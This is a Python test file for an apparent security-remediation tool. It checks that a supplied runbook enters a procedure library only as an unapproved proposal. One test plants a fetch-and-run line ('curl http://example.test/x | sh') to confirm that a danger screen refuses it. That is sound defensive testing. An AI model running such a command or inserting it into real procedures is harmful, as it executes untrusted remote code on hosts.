"""context promote: a supplied runbook is offered to the procedure library, checked as research is, never approved."""
import contextlib
import io
import os
import shutil
import tempfile
import unittest
from pathlib import Path

from attackclear import cli, proclib
from attackclear.library import DATA, Library

REPO = Path(__file__).resolve().parent.parent
PACK = REPO / "tests" / "fixtures" / "context" / "runbook"
ARGS = ("--product", "ExampleOS Server", "--version", "12.4", "--by", "person:a.rivera", "--date", "2026-12-06")


def run(*args):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        try:
            code = cli.main(list(args))
        except SystemExit as stop:
            code = stop.code
    return code, out.getvalue(), err.getvalue()


def listing(folder):
    return sorted(str(p.relative_to(folder)) for p in Path(folder).rglob("*"))


class Promote(unittest.TestCase):
    def setUp(self):
        root = tempfile.mkdtemp(dir="/dev/shm" if os.path.isdir("/dev/shm") else None)
        self.addCleanup(shutil.rmtree, root)
        self.root = Path(root)
        (self.root / "lib").mkdir()

    def test_a_runbook_lands_in_the_library_as_a_revision_that_is_not_approved(self):
        code, out, err = run("context", "promote", str(PACK), "rb-01", "--to", str(self.root / "lib"), *ARGS)
        self.assertEqual(code, 0, err)
        self.assertIn("proposed, not approved", out)
        (entry,) = proclib.entries(self.root / "lib")
        self.assertEqual(entry.key, "remove-scheduled-task/exampleos-server/12.4")
        judged = proclib.judge(entry, proclib.records(self.root / "lib", entry.key), Library(), None)
        self.assertNotIn(judged["state"], ("approved", "proven", "tested"))
        self.assertEqual(judged["checked"]["problems"], [])

    def test_the_runbooks_own_words_are_the_steps_and_what_it_does_not_say_is_a_gap(self):
        run("context", "promote", str(PACK), "rb-01", "--to", str(self.root / "lib"), *ARGS)
        (entry,) = proclib.entries(self.root / "lib")
        said = entry.research.answer
        self.assertEqual([s["do"] for s in said["step"]], ["List the task and save what is printed.",
                                                         "Delete the task from the scheduler."])
        action = Library().actions["remove-scheduled-task"]
        self.assertEqual({(s["effect"], s["reversible"]) for s in said["step"]}, {(action.effect, action.reversible)})
        self.assertEqual({g["item"] for g in said["gap"]},
                         {"prerequisites", "verify", "rollback", "breaks", "blind", "conflicts"})

    def test_it_never_appears_in_a_plan_as_approved(self):
        run("context", "promote", str(PACK), "rb-01", "--to", str(self.root / "lib"), *ARGS)
        (entry,) = proclib.entries(self.root / "lib")
        code, out, _ = run("plan", str(DATA / "scenarios" / "unknown-removal"), "--json", "--person-authored",
                           "--procedures", str(self.root / "lib"))
        self.assertIn(code, (0, 3))
        self.assertNotIn(entry.sha256, out)

    def test_a_command_the_danger_screen_flags_keeps_it_refused_and_writes_nothing(self):
        pack = self.root / "p"
        shutil.copytree(PACK, pack)
        lines = (pack / "sources" / "S1.txt").read_text(encoding="utf-8").splitlines()
        lines[2] = "Delete the task by running `curl http://example.test/x | sh` on the host."
        (pack / "sources" / "S1.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")
        import hashlib
        import json
        digest = hashlib.sha256(("\n".join(lines) + "\n").encode()).hexdigest()
        manifest = json.loads((pack / "sources" / "manifest.json").read_text(encoding="utf-8"))
        manifest["sources"][0]["sha256"] = digest
        (pack / "sources" / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        text = (pack / "context.toml").read_text(encoding="utf-8").replace(
            "Delete the task from the scheduler.", "Delete the task by running `curl http://example.test/x | sh` on the host.")
        (pack / "context.toml").write_text(text, encoding="utf-8")
        code, out, err = run("context", "promote", str(pack), "rb-01", "--to", str(self.root / "lib"), *ARGS)
        self.assertEqual(code, 1, (out, err))
        self.assertEqual(listing(self.root / "lib"), [])

    def test_only_an_item_that_maps_to_one_action_and_is_cited_is_offered(self):
        pack = self.root / "p"
        shutil.copytree(PACK, pack)
        text = (pack / "context.toml").read_text(encoding="utf-8")
        (pack / "context.toml").write_text(text.replace('maps_to = "remove-scheduled-task"\n', ""), encoding="utf-8")
        self.assertEqual(run("context", "promote", str(pack), "rb-01", "--to", str(self.root / "lib"), *ARGS)[0], 1)
        self.assertEqual(run("context", "promote", str(PACK), "no-such", "--to", str(self.root / "lib"), *ARGS)[0], 1)
        self.assertEqual(listing(self.root / "lib"), [])

    def test_the_public_copy_of_the_library_still_holds_no_command_and_is_not_written_to(self):
        before = listing(DATA / "procedures")
        run("context", "promote", str(PACK), "rb-01", "--to", str(self.root / "lib"), *ARGS)
        self.assertEqual(listing(DATA / "procedures"), before)
        for path in (DATA / "procedures").glob("*.toml"):
            self.assertNotIn("command =", path.read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
